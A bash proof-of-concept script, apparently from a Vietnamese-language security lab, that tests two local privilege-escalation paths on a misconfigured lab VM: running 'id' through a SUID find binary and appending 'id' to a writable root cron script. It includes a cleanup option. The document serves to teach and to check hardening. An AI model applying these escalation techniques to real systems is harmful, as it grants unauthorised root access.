#!/usr/bin/env bash
# poc-lpe.sh — CHỨNG MINH LEO THANG AN TOÀN (Proof of Concept), CHỈ chạy trên S1 của VM LAB.
# Chạy BẰNG tài khoản thường (tester), KHÔNG sudo. Lệnh DUY NHẤT được chạy bằng root là `id`,
# kết quả ghi ra tệp bằng chứng. Không tải mã ngoài, không sửa dữ liệu hệ thống, không mở shell.
# Chỉ minh hoạ 2 đường của bài: đường 4 (SUID lab-find) và đường 5 (script cron root).
#   ./scripts/poc-lpe.sh
# LƯU Ý: chạy trên S2 sẽ KHÔNG leo thang được (đó là điều cần chứng minh). Dọn dấu vết: --clean
set -uo pipefail

PROOF=/tmp/poc_root_proof.txt
CRON_SCRIPT=/usr/local/bin/lab-backup.sh
MARK="# POC-LPE"

if [[ ${1:-} == --clean ]]; then
  [[ -w $CRON_SCRIPT ]] && sed -i "/$MARK/d" "$CRON_SCRIPT" 2>/dev/null && echo "[+] Đã gỡ payload khỏi $CRON_SCRIPT"
  rm -f "$PROOF" 2>/dev/null && echo "[+] Đã xoá $PROOF"
  exit 0
fi

echo "### PoC leo thang | user=$(id -un) uid=$(id -u) | $(date -Is)"
[[ $(id -u) -eq 0 ]] && { echo "[!] Đang chạy bằng root — PoC phải chạy bằng tài khoản THƯỜNG. Dừng."; exit 1; }
: > "$PROOF" 2>/dev/null || true

echo
echo "== Đường 4: SUID /usr/local/bin/lab-find chạy 'id' với quyền chủ sở hữu =="
if [[ -u /usr/local/bin/lab-find ]]; then
  OUT=$(/usr/local/bin/lab-find /etc/hostname -maxdepth 0 -exec id \; 2>/dev/null | head -1)
  echo "  lab-find -exec id → $OUT"
  if grep -q 'euid=0\|uid=0' <<<"$OUT"; then
    echo "  [!] LEO THANG THÀNH CÔNG: lệnh chạy với quyền root (euid=0)"
    echo "[$(date -Is)] đường 4 (SUID lab-find): $OUT" >> "$PROOF"
  else
    echo "  [OK] không đạt quyền root qua đường này"
  fi
else
  echo "  [OK] không có SUID lab-find — đường 4 đã đóng (trạng thái S2)"
fi

echo
echo "== Đường 5: chèn 'id' vào script cron root $CRON_SCRIPT =="
if [[ -w $CRON_SCRIPT ]]; then
  grep -q "$MARK" "$CRON_SCRIPT" || printf '\nid >> %s %s\n' "$PROOF" "$MARK" >> "$CRON_SCRIPT"
  echo "  [!] GHI ĐƯỢC script cron — đã chèn 'id'. Cron chạy bằng root (mỗi 30 phút) sẽ ghi kết quả vào:"
  echo "      $PROOF"
  echo "      Kiểm sau khi cron chạy:  cat $PROOF   (dòng có uid=0 = leo thang thành công)"
  echo "      Dọn dấu vết:             ./scripts/poc-lpe.sh --clean"
else
  echo "  [OK] không ghi được $CRON_SCRIPT — đường 5 đã đóng (trạng thái S2)"
fi

echo
if [[ -s $PROOF ]]; then
  echo "=== Đã có bằng chứng chạy lệnh bằng root (đây là S1, cấu hình sai) ==="
  cat "$PROOF"
else
  echo "=== Không leo thang được đường nào — đây là trạng thái đã gia cố (S2) ==="
fi
